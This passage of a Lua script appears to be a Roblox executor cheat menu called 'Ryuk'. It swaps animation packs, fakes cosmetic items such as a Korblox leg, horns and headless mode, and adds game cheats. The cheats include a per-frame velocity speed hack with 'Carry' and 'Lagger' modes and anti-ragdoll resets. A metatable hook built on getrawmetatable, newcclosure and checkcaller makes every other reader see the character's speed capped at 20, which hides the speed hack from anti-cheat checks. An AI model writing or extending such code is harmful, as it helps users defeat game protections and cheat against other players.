		enableUnwalk()
		return true
	end
	if packName == "Hit Harder" then
		if unwalkActive then disableUnwalk() end
		if State.animEnabled then State.animEnabled=false; if setAnimToggle then setAnimToggle(false) end; stopAnimToggle() end
		if State.rembembiAnimEnabled then State.rembembiAnimEnabled=false; if setRembembiToggle then setRembembiToggle(false) end; stopRembembiAnim() end
		if State.zombieModeEnabled then State.zombieModeEnabled=false; if setZombieToggle then setZombieToggle(false) end; stopZombieMode() end
		if State.toyAnimEnabled then State.toyAnimEnabled=false; if setToyAnim then setToyAnim(false) end; revertToyAnim() end
		enableHitHarderAnim()
		return true
	end
	if packName == "Toy" then
		if unwalkActive then disableUnwalk() end
		if hitHarderActive then disableHitHarderAnim() end
		if State.animEnabled then State.animEnabled=false; if setAnimToggle then setAnimToggle(false) end; stopAnimToggle() end
		if State.rembembiAnimEnabled then State.rembembiAnimEnabled=false; if setRembembiToggle then setRembembiToggle(false) end; stopRembembiAnim() end
		if State.zombieModeEnabled then State.zombieModeEnabled=false; if setZombieToggle then setZombieToggle(false) end; stopZombieMode() end
		State.toyAnimEnabled = true
		if setToyAnim then setToyAnim(true) end
		applyToyAnim()
		return true
	end
	if packName == "Zombie" then
		if unwalkActive then disableUnwalk() end
		if hitHarderActive then disableHitHarderAnim() end
		if State.animEnabled then State.animEnabled=false; if setAnimToggle then setAnimToggle(false) end; stopAnimToggle() end
		if State.rembembiAnimEnabled then State.rembembiAnimEnabled=false; if setRembembiToggle then setRembembiToggle(false) end; stopRembembiAnim() end
		if State.toyAnimEnabled then State.toyAnimEnabled=false; if setToyAnim then setToyAnim(false) end; revertToyAnim() end
		State.zombieModeEnabled = true
		if setZombieToggle then setZombieToggle(true) end
		startZombieMode()
		return true
	end
	if packName == "OFF" then
		if unwalkActive then disableUnwalk() end
		if hitHarderActive then disableHitHarderAnim() end
		if State.animEnabled then State.animEnabled=false; if setAnimToggle then setAnimToggle(false) end; stopAnimToggle() end
		if State.rembembiAnimEnabled then State.rembembiAnimEnabled=false; if setRembembiToggle then setRembembiToggle(false) end; stopRembembiAnim() end
		if State.zombieModeEnabled then State.zombieModeEnabled=false; if setZombieToggle then setZombieToggle(false) end; stopZombieMode() end
		if State.toyAnimEnabled then State.toyAnimEnabled=false; if setToyAnim then setToyAnim(false) end; revertToyAnim() end
		resetAnimations()
		return true
	end

	local pack = AnimationPacks[packName]
	local animate = getAnimateScript()
	if not pack or not animate then return false end
	if unwalkActive then disableUnwalk() end
	if hitHarderActive then disableHitHarderAnim() end
	if State.animEnabled then State.animEnabled=false; if setAnimToggle then setAnimToggle(false) end; stopAnimToggle() end
	if State.rembembiAnimEnabled then State.rembembiAnimEnabled=false; if setRembembiToggle then setRembembiToggle(false) end; stopRembembiAnim() end
	if State.zombieModeEnabled then State.zombieModeEnabled=false; if setZombieToggle then setZombieToggle(false) end; stopZombieMode() end
	if State.toyAnimEnabled then State.toyAnimEnabled=false; if setToyAnim then setToyAnim(false) end; revertToyAnim() end

	backupAnimations(LP.Character)
	stopCurrentAnimations(LP.Character)
	setAnimId(animate.idle and animate.idle:FindFirstChild("Animation1"), pack.idle[1][1])
	setAnimId(animate.idle and animate.idle:FindFirstChild("Animation2"), pack.idle[2][1])
	setAnimId(animate.walk and animate.walk:FindFirstChild("WalkAnim"),   pack.walk)
	setAnimId(animate.run  and animate.run:FindFirstChild("RunAnim"),     pack.run)
	setAnimId(animate.jump and animate.jump:FindFirstChild("JumpAnim"),   pack.jump)
	setAnimId(animate.fall and animate.fall:FindFirstChild("FallAnim"),   pack.fall)
	setAnimId(animate.climb and animate.climb:FindFirstChild("ClimbAnim"),pack.climb)
	reloadAnimate(animate)
	return true
end

local function syncAnimationPackIndex()
	if selectedAnimationPack and type(selectedAnimationPack)=="string" then
		for i, name in ipairs(AnimationPackList) do
			if name == selectedAnimationPack then
				AnimationPackIndex = i
				return
			end
		end
	end
	selectedAnimationPack = "OFF"
	AnimationPackIndex = 1
end

local function _K7SaveAnimPackFile(pack)
	pcall(function()
		if writefile then writefile("RyukAnimPack.txt", tostring(pack or "OFF")) end
	end)
end

local function _K7LoadAnimPackFile()
	local p = nil
	pcall(function()
		if isfile and isfile("RyukAnimPack.txt") and readfile then
			p = readfile("RyukAnimPack.txt")
		end
	end)
	if type(p) == "string" then
		p = p:gsub("%s+", "")
		for _, name in ipairs(AnimationPackList) do
			if name == p then return p end
		end
	end
	return nil
end

local function applySavedAnimationPackToCharacter(char)
	char = char or LP.Character
	if not char then return end
	OriginalAnims = {}
	unwalkActive = false
	hitHarderActive = false

	local disk = _K7LoadAnimPackFile()
	local pack = disk or selectedAnimationPack or "OFF"
	selectedAnimationPack = pack
	syncAnimationPackIndex()

	if not pack or pack == "OFF" then
		resetAnimations()
		return
	end

	task.spawn(function()
		local ok = false
		for attempt = 1, 10 do
			if not LP.Character or LP.Character ~= char then return end
			selectedAnimationPack = pack
			local animate = char:FindFirstChild("Animate") or char:WaitForChild("Animate", 1)
			if animate then
				ok = applyAnimationPack(pack)
				if ok then
					print("[Ryuk] Anim pack reapplied:", pack, "attempt", attempt)
					return
				end
			end
			task.wait(0.3)
		end
		if not ok then
			warn("[Ryuk] Anim pack reapply failed (kept selection):", pack)
		end
	end)
end

-- ============================================================

-- ============================================================
-- KORBLOX (imported from K7)
-- ============================================================
local KORBLOX_MESH_ID = "rbxassetid://101851696"
local KORBLOX_TEXTURE_ID = "rbxassetid://101851254"
local DARK_GREY_COLOR = Color3.fromRGB(64, 64, 64)

local function applyKorbloxToChar(char, enabled)
    if not char then return end
    local humanoid = char:FindFirstChildOfClass("Humanoid")
    if not humanoid then return end

    if enabled then
        if humanoid.RigType == Enum.HumanoidRigType.R6 then
            local rightLeg = char:FindFirstChild("Right Leg")
            if rightLeg then
                for _, child in ipairs(rightLeg:GetChildren()) do
                    if child:IsA("SpecialMesh") or child:IsA("CharacterMesh") then
                        child:Destroy()
                    end
                end
                rightLeg.Color = DARK_GREY_COLOR
                rightLeg:GetPropertyChangedSignal("Color"):Connect(function()
                    if rightLeg.Color ~= DARK_GREY_COLOR then
                        rightLeg.Color = DARK_GREY_COLOR
                    end
                end)
                local mesh = Instance.new("SpecialMesh")
                mesh.MeshType = Enum.MeshType.FileMesh
                mesh.MeshId = KORBLOX_MESH_ID
                mesh.TextureId = KORBLOX_TEXTURE_ID
                mesh.Scale = Vector3.new(1, 1, 1)
                mesh.Name = "KorbloxMesh"
                mesh.Parent = rightLeg
            end
        elseif humanoid.RigType == Enum.HumanoidRigType.R15 then
            local rightUpperLeg = char:FindFirstChild("RightUpperLeg")
            if rightUpperLeg then
                rightUpperLeg.Transparency = 1
                local rightLowerLeg = char:FindFirstChild("RightLowerLeg")
                local rightFoot = char:FindFirstChild("RightFoot")
                if rightLowerLeg then rightLowerLeg.Transparency = 1 end
                if rightFoot then rightFoot.Transparency = 1 end

                local oldKorblox = char:FindFirstChild("KorbloxLeg")
                if oldKorblox then oldKorblox:Destroy() end

                local korbloxLeg = Instance.new("Part")
                korbloxLeg.Name = "KorbloxLeg"
                korbloxLeg.Size = Vector3.new(1, 2, 1)
                korbloxLeg.Anchored = false
                korbloxLeg.CanCollide = false
                korbloxLeg.Color = DARK_GREY_COLOR
                korbloxLeg.Parent = char

                local mesh = Instance.new("SpecialMesh")
                mesh.MeshType = Enum.MeshType.FileMesh
                mesh.MeshId = KORBLOX_MESH_ID
                mesh.TextureId = KORBLOX_TEXTURE_ID
                mesh.Scale = Vector3.new(1, 1, 1)
                mesh.Name = "KorbloxMesh"
                mesh.Parent = korbloxLeg

                local weld = Instance.new("Weld")
                weld.Part0 = rightUpperLeg
                weld.Part1 = korbloxLeg
                weld.C0 = CFrame.new(0, -0.8, 0)
                weld.Name = "KorbloxWeld"
                weld.Parent = korbloxLeg
            end
        end
    else
        if humanoid.RigType == Enum.HumanoidRigType.R6 then
            local rightLeg = char:FindFirstChild("Right Leg")
            if rightLeg then
                for _, child in ipairs(rightLeg:GetChildren()) do
                    if child:IsA("SpecialMesh") and child.Name == "KorbloxMesh" then
                        child:Destroy()
                    end
                end
                rightLeg.Color = Color3.fromRGB(255, 255, 255)
            end
        elseif humanoid.RigType == Enum.HumanoidRigType.R15 then
            local rightUpperLeg = char:FindFirstChild("RightUpperLeg")
            if rightUpperLeg then
                rightUpperLeg.Transparency = 0
                local rightLowerLeg = char:FindFirstChild("RightLowerLeg")
                local rightFoot = char:FindFirstChild("RightFoot")
                if rightLowerLeg then rightLowerLeg.Transparency = 0 end
                if rightFoot then rightFoot.Transparency = 0 end
                local korbloxLeg = char:FindFirstChild("KorbloxLeg")
                if korbloxLeg then korbloxLeg:Destroy() end
            end
        end
    end
end

local function toggleKorblox(on)
    State.korbloxEnabled = on
    local char = LP.Character
    if char then applyKorbloxToChar(char, on) end
    if setKorbloxToggle then setKorbloxToggle(on) end
    task.defer(function() if saveConfig then pcall(saveConfig, true) end end)
end

State.trackConnection(LP.CharacterAdded:Connect(function(char)
    task.wait(0.5)
    if not State.instanceToken.alive then return end
    if State.korbloxEnabled then
        applyKorbloxToChar(char, true)
    end
end))

-- ============================================================
-- TOY ANIMATION FUNCTIONS
-- ============================================================
local TOY_ANIMS = {
    idle1 = "http://www.roblox.com/asset/?id=782841498",
    idle2 = "http://www.roblox.com/asset/?id=782845736",
    walk  = "http://www.roblox.com/asset/?id=782843345",
    run   = "http://www.roblox.com/asset/?id=782842708",
    jump  = "http://www.roblox.com/asset/?id=782847020",
    climb = "http://www.roblox.com/asset/?id=782843869",
    fall  = "http://www.roblox.com/asset/?id=782846423",
}

function applyToyAnim()
    local anim = getAnimateScript()
    if not anim then return end
    if not State.toyOriginalAnims then
        State.toyOriginalAnims = {
            idle1 = anim.idle.Animation1.AnimationId,
            idle2 = anim.idle.Animation2.AnimationId,
            walk  = anim.walk.WalkAnim.AnimationId,
            run   = anim.run.RunAnim.AnimationId,
            jump  = anim.jump.JumpAnim.AnimationId,
            climb = anim.climb.ClimbAnim.AnimationId,
            fall  = anim.fall.FallAnim.AnimationId,
        }
    end
    anim.idle.Animation1.AnimationId = TOY_ANIMS.idle1
    anim.idle.Animation2.AnimationId = TOY_ANIMS.idle2
    anim.walk.WalkAnim.AnimationId = TOY_ANIMS.walk
    anim.run.RunAnim.AnimationId = TOY_ANIMS.run
    anim.jump.JumpAnim.AnimationId = TOY_ANIMS.jump
    anim.climb.ClimbAnim.AnimationId = TOY_ANIMS.climb
    anim.fall.FallAnim.AnimationId = TOY_ANIMS.fall
    local hum = LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
    if hum then hum.Jump = true end
end

function revertToyAnim()
    local anim = getAnimateScript()
    if not anim or not State.toyOriginalAnims then return end
    anim.idle.Animation1.AnimationId = State.toyOriginalAnims.idle1
    anim.idle.Animation2.AnimationId = State.toyOriginalAnims.idle2
    anim.walk.WalkAnim.AnimationId = State.toyOriginalAnims.walk
    anim.run.RunAnim.AnimationId = State.toyOriginalAnims.run
    anim.jump.JumpAnim.AnimationId = State.toyOriginalAnims.jump
    anim.climb.ClimbAnim.AnimationId = State.toyOriginalAnims.climb
    anim.fall.FallAnim.AnimationId = State.toyOriginalAnims.fall
    State.toyOriginalAnims = nil
end
-- ============================================================

State._autoSwitchWasSteal = nil
State.syncSpeedMode = function(isCarry)
	State.speedToggled = isCarry and true or false
	if UI.modeValLbl then UI.modeValLbl.Text = State.speedToggled and "Carry" or "Normal" end
	if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(State.speedToggled) end
end

State.updateAutoSwitchSpeed = function()
	if not State.autoSwitchSpeedEnabled then return end
	local char = LP.Character
	if not char then return end
	local hum = char:FindFirstChildOfClass("Humanoid")
	if not hum then return end

	local isStealSpeed = hum.WalkSpeed < 25
	if isStealSpeed == State._autoSwitchWasSteal and State.speedToggled == isStealSpeed then return end
	State._autoSwitchWasSteal = isStealSpeed
	State.syncSpeedMode(isStealSpeed)
end

task.spawn(function()
	while State.instanceToken.alive and task.wait(0.1) do
		State.updateAutoSwitchSpeed()
	end
end)

local antiDesyncDummy = nil

local LOGO_ID = "rbxassetid://113017732219509"
local IMG_BG  = "rbxassetid://113017732219509"
local IMG_RIGHT_PANEL = "rbxassetid://120352468528174"

-- ============================================================
-- S2 SPEED BOOST (SYNCHRONIZED WITH STATE - MULTI-MODE)
-- ============================================================
-- Modes: 0 = Normal, 1 = Carry, 2 = Lagger Normal, 3 = Lagger Carry
local s2SpeedMode = 0

local MOVE_KEYS = {
    [Enum.KeyCode.W] = true, [Enum.KeyCode.A] = true,
    [Enum.KeyCode.S] = true, [Enum.KeyCode.D] = true,
}
local lastMoveDir = Vector3.zero

-- Caps what anything outside our own script sees when it reads the
-- HumanoidRootPart's velocity (clamped to a believable 20), while our own
-- script's reads (checkcaller()==true) still get the true, uncapped value.
local velChecked = {}
local hookedVelParts = {}

local function setupVelChecked(char)
    velChecked = {}
    if not char then return end
    local hrp = char:WaitForChild("HumanoidRootPart", 5)
    if hrp then velChecked[hrp] = true end
    return hrp
end

local function hookVelHRP(hrp)
    if not hrp or hookedVelParts[hrp] then return end
    hookedVelParts[hrp] = true
    local mt = getrawmetatable(hrp)
    if not mt then return end
    setreadonly(mt, false)
    local originalVelIndex = rawget(mt, "__index")
    mt.__index = newcclosure(function(self, key)
        if not checkcaller() and velChecked[self] and (key == "AssemblyLinearVelocity" or key == "Velocity") then
            local real
            if type(originalVelIndex) == "function" then
                real = originalVelIndex(self, key)
            elseif type(originalVelIndex) == "table" then
                real = originalVelIndex[key]
            end
            if real.Magnitude > 20 then
                return real.Unit * 20
            end
            return real
        end
        if type(originalVelIndex) == "function" then
            return originalVelIndex(self, key)
        elseif type(originalVelIndex) == "table" then
            return originalVelIndex[key]
        end
    end)
    setreadonly(mt, true)
end

if LP.Character then
    local hrp = setupVelChecked(LP.Character)
    hookVelHRP(hrp)
end
LP.CharacterAdded:Connect(function(char)
    hookedVelParts = {}
    local hrp = setupVelChecked(char)
    hookVelHRP(hrp)
end)

-- Get active speed from State table (synchronized with GUI)
local function getActiveMoveSpeed()
    if s2SpeedMode == 0 then
        return tonumber(State.normalSpeed) or 60
    elseif s2SpeedMode == 1 then
        return tonumber(State.carrySpeed) or 30
    elseif s2SpeedMode == 2 then
        return tonumber(State.burstNormalSpeed) or 30
    elseif s2SpeedMode == 3 then
        return tonumber(State.burstCarrySpeed) or 15
    end
    return 60
end

local function getSpeedModeName()
    if s2SpeedMode == 0 then return "Normal"
    elseif s2SpeedMode == 1 then return "Carry"
    elseif s2SpeedMode == 2 then return "Lagger"
    elseif s2SpeedMode == 3 then return "Lagger Carry"
    end
    return "Normal"
end

local function applyVel(part, targetVel)
    if State.autoBatToggled then return end
    if not part or not part.Parent then return end
    local mass = part.AssemblyMass
    if mass and mass > 0 then
        local delta = targetVel - part.AssemblyLinearVelocity
        part:ApplyImpulse(delta * mass)
    else
        part.AssemblyLinearVelocity = targetVel
    end
end

local function applyVelocitySpeed(dir, speed)
    if State.autoBatToggled then return end
    if State.autoRouteRunning then return end -- Auto Route controls movement while running
    local char = LP.Character
    local hum = char and char:FindFirstChildOfClass("Humanoid")
    local root = char and char:FindFirstChild("HumanoidRootPart")
    if not char or not hum or not root or hum.Health <= 0 then return end

    if dir and dir.Magnitude > 0.05 then
        pcall(function()
            if root.SetNetworkOwner then root:SetNetworkOwner(LP) end
        end)
        local unit = dir.Unit
        root.AssemblyLinearVelocity = Vector3.new(unit.X * speed, root.AssemblyLinearVelocity.Y, unit.Z * speed)
    else
        root.AssemblyLinearVelocity = Vector3.new(0, root.AssemblyLinearVelocity.Y, 0)
    end
end

local function isRagdollState(hum)
    if not hum then return true end
    local st = hum:GetState()
    return hum.PlatformStand or st == Enum.HumanoidStateType.Physics or st == Enum.HumanoidStateType.Ragdoll or st == Enum.HumanoidStateType.FallingDown
end

RunService.RenderStepped:Connect(function()
    local char = LP.Character
    local hum = char and char:FindFirstChildOfClass("Humanoid")
    local hrp = char and char:FindFirstChild("HumanoidRootPart")
    if not hum or not hrp then return end
    if isRagdollState(hum) then lastMoveDir = Vector3.zero; return end

    local md = hum.MoveDirection
    local spd = getActiveMoveSpeed()
    local dir = nil
    if md.Magnitude > 0 then
        lastMoveDir = md
        dir = md
    elseif lastMoveDir.Magnitude > 0 then
        for key in pairs(MOVE_KEYS) do
            if UIS:IsKeyDown(key) then dir = lastMoveDir; break end
        end
    end
    applyVelocitySpeed(dir, spd)
end)

local function setS2SpeedMode(mode)
    s2SpeedMode = math.clamp(tonumber(mode) or 0, 0, 3)
    local isCarry = s2SpeedMode == 1 or s2SpeedMode == 3
    State.speedToggled = isCarry
    State.burstActive = s2SpeedMode >= 2
    if UI.modeValLbl then UI.modeValLbl.Text = getSpeedModeName() end
    if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(isCarry) end
    if mobBtnRefs.lagger then mobBtnRefs.lagger(State.burstActive) end
end

-- Keep automatic carry detection compatible with Normal and Lagger modes.
State.syncSpeedMode = function(isCarry)
    local laggerEnabled = s2SpeedMode >= 2
    setS2SpeedMode(laggerEnabled and (isCarry and 3 or 2) or (isCarry and 1 or 0))
end

function cycleS2SpeedMode()
    local laggerEnabled = s2SpeedMode >= 2
    local isCarry = s2SpeedMode == 1 or s2SpeedMode == 3
    setS2SpeedMode(laggerEnabled and (isCarry and 2 or 3) or (isCarry and 0 or 1))
end

function _G.S2SpeedSetNormal() setS2SpeedMode(0) end
function _G.S2SpeedSetCarry() setS2SpeedMode(1) end
function _G.S2SpeedSetLaggerNormal() setS2SpeedMode(2) end
function _G.S2SpeedSetLaggerCarry() setS2SpeedMode(3) end

-- Lagger is a mode modifier: it keeps the currently selected Normal/Carry side.
State.setBurstMode = function(on)
    local isCarry = s2SpeedMode == 1 or s2SpeedMode == 3
    setS2SpeedMode(on and (isCarry and 3 or 2) or (isCarry and 1 or 0))
end

-- Speed boost compatibility function for existing code
local function updateSpeedBoost()
    -- No-op: speed is now handled by the S2 speed system above
end

-- ============================================================
-- HEADLESS TOGGLE
-- ============================================================
local headlessHidden = false

local function toggleHeadless()
    local char = LP.Character
    if not char then return end
    
    local head = char:FindFirstChild("Head")
    if not head then return end
    
    headlessHidden = not headlessHidden
    State.headlessEnabled = headlessHidden
    
    if headlessHidden then
        head.Transparency = 1
        head.CanCollide = false
        for _, child in ipairs(head:GetChildren()) do
            if child:IsA("Decal") then
                child.Transparency = 1
            end
        end
        for _, child in ipairs(char:GetChildren()) do
            if child:IsA("Accessory") then
                local name = child.Name:lower()
                if name:find("face") or name:find("mask") or name:find("sunglass") or name:find("glasses") then
                    if child.Handle then child.Handle.Transparency = 1 end
                end
            end
        end
        print("✅ Headless ENABLED")
    else
        head.Transparency = 0
        head.CanCollide = true
        for _, child in ipairs(head:GetChildren()) do
            if child:IsA("Decal") then
                child.Transparency = 0
            end
        end
        for _, child in ipairs(char:GetChildren()) do
            if child:IsA("Accessory") then
                local name = child.Name:lower()
                if name:find("face") or name:find("mask") or name:find("sunglass") or name:find("glasses") then
                    if child.Handle then child.Handle.Transparency = 0 end
                end
            end
        end
        print("✅ Headless DISABLED")
    end
end

State.trackConnection(LP.CharacterAdded:Connect(function(char)
    task.wait(1.5)
    if not State.instanceToken.alive then return end
    if headlessHidden then
        local head = char:FindFirstChild("Head")
        if head then
            head.Transparency = 1
            head.CanCollide = false
            for _, child in ipairs(head:GetChildren()) do
                if child:IsA("Decal") then
                    child.Transparency = 1
                end
            end
        end
    end
end))

-- ============================================================
-- GREEN HORNS TOGGLE
-- ============================================================
local HORN_MESH_ID = 215680403
local HORN_TEXTURE_ID = 1744057070
local hornsActive = false
local hornParts = {}

local function toggleGreenHorns()
    local char = LP.Character
    if not char then return end
    
    local head = char:FindFirstChild("Head")
    if not head then return end
    
    hornsActive = not hornsActive
    State.greenHornsEnabled = hornsActive
    
    if hornsActive then
        for _, v in pairs(char:GetChildren()) do
            if v.Name == "GreenHorn" or v.Name == "HornFireHolder" then
                v:Destroy()
            end
        end
        hornParts = {}
        
        local horn = Instance.new("Part")
        horn.Name = "GreenHorn"
        horn.Size = Vector3.new(1.5, 1.5, 1.5)
        horn.CanCollide = false
        horn.Anchored = false
        horn.Transparency = 0
        horn.Material = Enum.Material.SmoothPlastic
        horn.Color = Color3.fromRGB(255, 255, 255)
        horn.Parent = char
        
        local mesh = Instance.new("SpecialMesh")
        mesh.MeshId = "rbxassetid://" .. HORN_MESH_ID
        mesh.TextureId = "rbxassetid://" .. HORN_TEXTURE_ID
        mesh.Parent = horn
        
        local weld = Instance.new("Weld")
        weld.Part0 = head
        weld.Part1 = horn
        weld.C0 = CFrame.new(0, 1.2, 0)
        weld.Parent = horn
        
        table.insert(hornParts, horn)
        
        local fireHolder = Instance.new("Part")
        fireHolder.Name = "HornFireHolder"
        fireHolder.Size = Vector3.new(0.1, 0.1, 0.1)
        fireHolder.CanCollide = false
        fireHolder.Anchored = false
        fireHolder.Transparency = 1
        fireHolder.Parent = char
        
        local fireWeld = Instance.new("Weld")
        fireWeld.Part0 = head
        fireWeld.Part1 = fireHolder
        fireWeld.C0 = CFrame.new(0, 1.8, 0)
        fireWeld.Parent = fireHolder
        
        table.insert(hornParts, fireHolder)
        
        local fire = Instance.new("Fire")
        fire.Size = 3.5
        fire.Heat = 5
        fire.Color = Color3.fromRGB(0, 255, 100)
        fire.SecondaryColor = Color3.fromRGB(0, 200, 50)
        fire.Parent = fireHolder
        
        print("✅ Green Horns ENABLED")
    else
        for _, v in pairs(char:GetChildren()) do
            if v.Name == "GreenHorn" or v.Name == "HornFireHolder" then
                v:Destroy()
            end
        end
        hornParts = {}
        print("✅ Green Horns DISABLED")
    end
end

State.trackConnection(LP.CharacterAdded:Connect(function(char)
    task.wait(2)
    if not State.instanceToken.alive then return end
    if hornsActive then
        local head = char:FindFirstChild("Head")
        if head then
            local horn = Instance.new("Part")
            horn.Name = "GreenHorn"
            horn.Size = Vector3.new(1.5, 1.5, 1.5)
            horn.CanCollide = false
            horn.Anchored = false
            horn.Transparency = 0
            horn.Material = Enum.Material.SmoothPlastic
            horn.Color = Color3.fromRGB(255, 255, 255)
            horn.Parent = char
            local mesh = Instance.new("SpecialMesh")
            mesh.MeshId = "rbxassetid://" .. HORN_MESH_ID
            mesh.TextureId = "rbxassetid://" .. HORN_TEXTURE_ID
            mesh.Parent = horn
            local weld = Instance.new("Weld")
            weld.Part0 = head
            weld.Part1 = horn
            weld.C0 = CFrame.new(0, 1.2, 0)
            weld.Parent = horn
            local fireHolder = Instance.new("Part")
            fireHolder.Name = "HornFireHolder"
            fireHolder.Size = Vector3.new(0.1, 0.1, 0.1)
            fireHolder.CanCollide = false
            fireHolder.Anchored = false
            fireHolder.Transparency = 1
            fireHolder.Parent = char
            local fireWeld = Instance.new("Weld")
            fireWeld.Part0 = head
            fireWeld.Part1 = fireHolder
            fireWeld.C0 = CFrame.new(0, 1.8, 0)
            fireWeld.Parent = fireHolder
            local fire = Instance.new("Fire")
            fire.Size = 3.5
            fire.Heat = 5
            fire.Color = Color3.fromRGB(0, 255, 100)
            fire.SecondaryColor = Color3.fromRGB(0, 200, 50)
            fire.Parent = fireHolder
        end
    end
end))

-- ============================================================
-- IMPROVED ANTI-RAGDOLL
-- ============================================================
local antiRagdollResetCooldown = 0

local function forceAntiRagdollReset()
    local char = LP.Character
    if not char then return end
    local hum = char:FindFirstChildOfClass("Humanoid")
    local root = char:FindFirstChild("HumanoidRootPart")
    if not hum or not root or hum.Health <= 0 then return end

    pcall(function()
        hum:ChangeState(Enum.HumanoidStateType.GettingUp)
        root.Velocity = Vector3.zero
        root.RotVelocity = Vector3.zero
        root.AssemblyLinearVelocity = Vector3.zero
        root.AssemblyAngularVelocity = Vector3.zero

        for _, obj in ipairs(char:GetDescendants()) do
            if obj:IsA("Motor6D") then obj.Enabled = true end
            if obj:IsA("Constraint") then obj.Enabled = true end
        end

        workspace.CurrentCamera.CameraSubject = hum

        local PM = LP.PlayerScripts:FindFirstChild("PlayerModule")
        if PM then
            local CM = require(PM:FindFirstChild("ControlModule"))
            if CM then CM:Enable() end
        end

        hum.AutoRotate = true
        hum.PlatformStand = false
        hum.Sit = false
    end)
end

State.antiRagdollMode = State.antiRagdollMode or "V1"
local function ryukApplySplatterReset(char, hum, root)
    pcall(function() LP:SetAttribute("RagdollEndTime", workspace:GetServerTimeNow()) end)
    for _, d in ipairs(char:GetDescendants()) do
        if d:IsA("BallSocketConstraint") then pcall(function() d:Destroy() end)
        elseif d:IsA("Attachment") and d.Name:find("RagdollAttachment") then pcall(function() d:Destroy() end) end
    end
    for _, obj in ipairs(char:GetDescendants()) do
        if obj:IsA("Motor6D") and not obj.Enabled then obj.Enabled = true end
    end
    if hum.Health > 0 then pcall(function() hum:ChangeState(Enum.HumanoidStateType.Running) end) end
    if workspace.CurrentCamera then workspace.CurrentCamera.CameraSubject = hum end
    root.Anchored = false
    root.AssemblyLinearVelocity = Vector3.zero
    root.AssemblyAngularVelocity = Vector3.zero
end

startAntiRagdoll = function()
    if Conns.antiRag then return end
    State.antiRagdollEnabled = true
    antiRagdollResetCooldown = 0
    Conns.antiRag = RunService.Heartbeat:Connect(function()
        if not State.antiRagdollEnabled then return end
        local char = LP.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hum or hum.Health <= 0 then return end
        local root = char:FindFirstChild("HumanoidRootPart")
        local state = hum:GetState()
        local isRagdolled = hum.PlatformStand or state == Enum.HumanoidStateType.Physics or
            state == Enum.HumanoidStateType.Ragdoll or state == Enum.HumanoidStateType.FallingDown

        if State.antiRagdollMode == "V2" then
            -- V2 (No Splatter)
            if isRagdolled then
                local now = tick()
                if now - antiRagdollResetCooldown > 0.15 then
                    antiRagdollResetCooldown = now
                    forceAntiRagdollReset()
                end
            end
            return
        end

        -- V1 (Splatter)
        if not root then return end
        local endTime = LP:GetAttribute("RagdollEndTime")
        if endTime and (endTime - workspace:GetServerTimeNow()) > 0 then isRagdolled = true end
        if isRagdolled then ryukApplySplatterReset(char, hum, root) end
    end)
end

stopAntiRagdoll = function()
    State.antiRagdollEnabled = false
    if Conns.antiRag then
        Conns.antiRag:Disconnect()
        Conns.antiRag = nil
    end
    antiRagdollResetCooldown = 0
end

-- ============================================================
-- RAGDOLL TIMER
-- ============================================================
local _rtTimerActive = false
local _rtTimerDuration = 3.0

local function ragdollToolDuration(toolName)
    local name = string.lower(tostring(toolName or ""))
    if name:find("medusa", 1, true) then return 3.6 end
    if name:find("bat", 1, true) or name:find("slap", 1, true) then return 2.6 end
    return nil
end

local function getRagdollTimerDuration(char, hum)
    for _, holder in ipairs({char, hum, LP}) do
        if holder then
            for _, attributeName in ipairs({"LastHitTool", "LastHit", "HitBy", "RagdollSource"}) do
                local duration = ragdollToolDuration(holder:GetAttribute(attributeName))
                if duration then return duration end
            end
        end
    end

    local root = char and char:FindFirstChild("HumanoidRootPart")
    if not root then return 3.0 end
    local closestHitDistance = math.huge
    local closestHitDuration = nil
    for _, player in ipairs(Players:GetPlayers()) do
        local otherChar = player ~= LP and player.Character
        local otherRoot = otherChar and otherChar:FindFirstChild("HumanoidRootPart")
        if otherRoot then
            local distance = (otherRoot.Position - root.Position).Magnitude
            if distance <= 35 then
                for _, child in ipairs(otherChar:GetChildren()) do
                    if child:IsA("Tool") then
                        local duration = ragdollToolDuration(child.Name)
                        if duration and distance < closestHitDistance then
                            closestHitDistance = distance
                            closestHitDuration = duration
                        end
                    end
                end
            end
        end
    end
    return closestHitDuration or 3.0
end

local function isConfirmedRagdoll(char, hum)
    if not char or not hum or hum.Health <= 0 then return false end
    local state = hum:GetState()
    if state == Enum.HumanoidStateType.Ragdoll then return true end
    if char:GetAttribute("Ragdoll") == true or char:GetAttribute("Ragdolled") == true
        or hum:GetAttribute("Ragdoll") == true or hum:GetAttribute("Ragdolled") == true then
        return true
    end
    local ragdollUntil = LP:GetAttribute("RagdollEndTime")
    if type(ragdollUntil) == "number" and ragdollUntil > workspace:GetServerTimeNow() then return true end
    return state == Enum.HumanoidStateType.Physics
        or state == Enum.HumanoidStateType.FallingDown
end

local function getRagTimerColor(t)
    return Color3.fromRGB(80, 220, 80)
end

local function getRagTimerLbl()
    local char = LP.Character
    if not char then return nil end
    local head = char:FindFirstChild("Head")
    if not head then return nil end
    local bb = head:FindFirstChild("RyukRagdollTimer")
    if not bb then return nil end
    return bb:FindFirstChild("RagdollTimerLbl")
end

local function setupRagTimerGui(char)
    if not State.ragdollCountdownEnabled then return end
    if not char then return end
    
    local head = char:FindFirstChild("Head")
    if not head then return end
    
    local oldBB = head:FindFirstChild("RyukRagdollTimer")
    if oldBB then oldBB:Destroy() end
    
    local bb = Instance.new("BillboardGui")
    bb.Name = "RyukRagdollTimer"
    bb.Size = UDim2.new(0, 200, 0, 50)
    bb.StudsOffset = Vector3.new(0, 2.5, 0)
    bb.AlwaysOnTop = true
    bb.LightInfluence = 0
    bb.Parent = head
    
    local lbl = Instance.new("TextLabel", bb)
    lbl.Name = "RagdollTimerLbl"
    lbl.Size = UDim2.new(1, 0, 1, 0)
    lbl.BackgroundTransparency = 1
    lbl.Text = ""
    lbl.Visible = false
    lbl.TextColor3 = Color3.fromRGB(80, 220, 80)
    lbl.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    lbl.TextStrokeTransparency = 0
    lbl.Font = Enum.Font.GothamBlack
    lbl.TextSize = 28
    lbl.TextXAlignment = Enum.TextXAlignment.Center
    lbl.ZIndex = 10
end

local function startRagTimerGui()
    if _rtTimerActive then return end
    if not State.ragdollCountdownEnabled then return end
    _rtTimerActive = true
    
    task.spawn(function()
        local char = LP.Character
        local hum = char and char:FindFirstChildOfClass("Humanoid")
        _rtTimerDuration = getRagdollTimerDuration(char, hum)
